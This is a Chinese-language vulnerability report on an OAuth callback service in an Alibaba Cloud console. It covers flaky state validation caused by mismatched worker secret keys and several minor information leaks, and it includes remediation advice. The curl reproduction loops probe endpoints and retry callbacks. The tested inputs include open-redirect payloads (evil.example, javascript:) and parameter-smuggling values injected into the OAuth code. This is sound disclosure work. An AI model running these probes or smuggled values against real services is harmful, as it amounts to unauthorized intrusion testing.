## 漏洞概述

目标：内网 `https://<IP>:443`（阿里云 console 组件 `oauth-callback-server`，前置 Tengine/2.5.15，后端 Flask）。

- `/oauth/callback` 无任何鉴权即可触达服务端 OAuth token 交换逻辑；
- 其 state 校验依赖 Flask 会话（itsdangerous 签名 cookie），多 worker 各自持有不同 `SECRET_KEY`，导致同一 cookie+state 的校验**概率性失效**（实测 16 发命中 2 次，单批 12 发命中 3 次、10 发命中 1 次，约 10%~25%）；
- state 通过后，服务端携带真实 `client_id` 与 client_secret 请求 `signin.aliyun.com`，并把上游 400 响应体（request_id / error / error_description）原样放进 502 message 返回；
- `/healthz` 零鉴权返回宿主机 UTC 时钟；超长 URL 的 Tengine 414 页回显内部 ECS 主机名与本地时间。

## 影响

- 信息泄露：上游错误体、健康检查时钟、内部主机名。均不含凭据或用户数据。
- 逻辑缺陷：state 校验概率性失效，构成 OAuth 登录 CSRF 的前置条件；但要求受害者浏览器能从内网访问该服务并已在 console 完成 SSO。
- **未取得任何权限 / 数据 / 会话**：无合法 authorization code 时通过 state 校验只得 `invalid_grant` oracle，无法换取 token，也无法反推 client_secret。

## 复现步骤

```bash
IP=<目标IP>
CK=/tmp/ck.txt

# 0) 端点枚举（建基线）
curl -sk --noproxy '*' -i "https://$IP/"
curl -sk --noproxy '*' -i "https://$IP/healthz"
for p in health status version metrics config debug/pprof/ oauth/token \
         oauth/introspect session api admin sites robots.txt; do
  curl -sk --noproxy '*' -o /dev/null -w "$p %{http_code} %{size_download}\n" "https://$IP/$p"
done

# 1) 未带 code
curl -sk --noproxy '*' -i "https://$IP/oauth/callback"
# -> 400 {"message":"Missing OAuth code","ok":false}

# 2) 登录取 session（state 在签名 cookie 里，随机 43 位）
curl -sk --noproxy '*' -c "$CK" -i "https://$IP/login?site=<site>&return_url=https://evil.example/"
# -> 302 Location: https://signin.aliyun.com/oauth2/v1/auth?response_type=code
#      &client_id=<公开client_id>&redirect_uri=...%2Foauth%2Fcallback&scope=openid+aliuid&state=<random43>
#    Set-Cookie: session=<base64>.<sig>   （内含 oauth_state）
#    return_url 不进入 Location -> 无开放重定向

# 3) 打回调：必须多发（state 校验概率性失效）
STATE=<第2步 Location 里的 state>
for i in $(seq 1 16); do
  curl -sk --noproxy '*' -b "$CK" -w " <- %{http_code}\n" \
    "https://$IP/oauth/callback?code=test&state=$STATE"
  sleep 0.3
done

# 命中态（约 1/8）：
# 502 {"message":"OAuth token request failed: {\"request_id\":\"<uuid>\",
#      \"error_description\":\"code is invalid\",\"http_code\":400,
#      \"error\":\"invalid_grant\"}","ok":false}
# 未命中态：
# 400 {"message":"Invalid OAuth state"}

# 4) 健康检查时钟
curl -sk --noproxy '*' -i "https://$IP/healthz"
# -> 200 {"ok":true,"time":"2026-11-03T17:51:14.178085Z"}
```

## 判据（三态）

| 响应 | 含义 |
|---|---|
| `400 {"message":"Missing OAuth code"}` | 端点存在且无鉴权（先决条件成立） |
| `400 {"message":"Invalid OAuth state"}` | state 被拒；换新 `/login` 的 cookie+state 再试，单发失败不算证否 |
| `502 {"message":"OAuth token request failed: {...上游 JSON...}"}` | state 通过，服务端代为交换并回吐上游错误体（本条成立） |

### 区分「多 worker SECRET_KEY 不一致」与「state 一次性消费」
- 同一 keep-alive 连接连发 8 次全 400，而新建连接循环能命中 → 只有签名该 cookie 的 worker 认，属多 worker 密钥不一致；
- 同一 cookie 第二次起稳定失败、新登录可用 → state 一次性消费。

## 已证否的路子

1. **开放重定向**：`site`、`return_url` 全变体（空、`../`、`<script>`、`//evil.example`、`javascript:`）均 302 到同一硬编码授权 URL，`return_url` 不进入 Location。
2. **参数走私**：`code=test%26grant_type%3Dclient_credentials`、`code=test%26client_id%3Dbad%26client_secret%3Dbad`，命中 state 后上游仍为 `invalid_grant`（而非 `invalid_client`/`unsupported_grant_type`）→ code 被正确 urlencode，无法注入授权参数。
3. **方法/异常面**：`POST /oauth/callback` → 405（`Allow: OPTIONS,HEAD,GET`）；坏 cookie → 400；无 500/Werkzeug 调试页。
4. **额外管理/调试面**：`/health /status /version /metrics /config /debug/pprof/ /oauth/token /oauth/introspect /session /api /admin /sites /robots.txt` 全 404/207B。

## 常见失败原因

- **只发 1–2 发就判死**（命中率 10%~25%，必须 ≥8 发，且可每次换新 `/login` cookie 再打）；
- 走了本机 HTTP 代理打不到内网，务必 `--noproxy '*'`；
- 用 POST 触发 → 405。

## 修复建议

- 为所有 worker 统一下发固定 `SECRET_KEY`（或改用集中会话存储），修复 state 概率性失效；
- token 交换失败时对外只返回通用错误，不转发上游 request_id / error_description；
- `/healthz` 改为仅内网探活或去掉时钟；关闭 Tengine 错误页中的内部主机名回显。
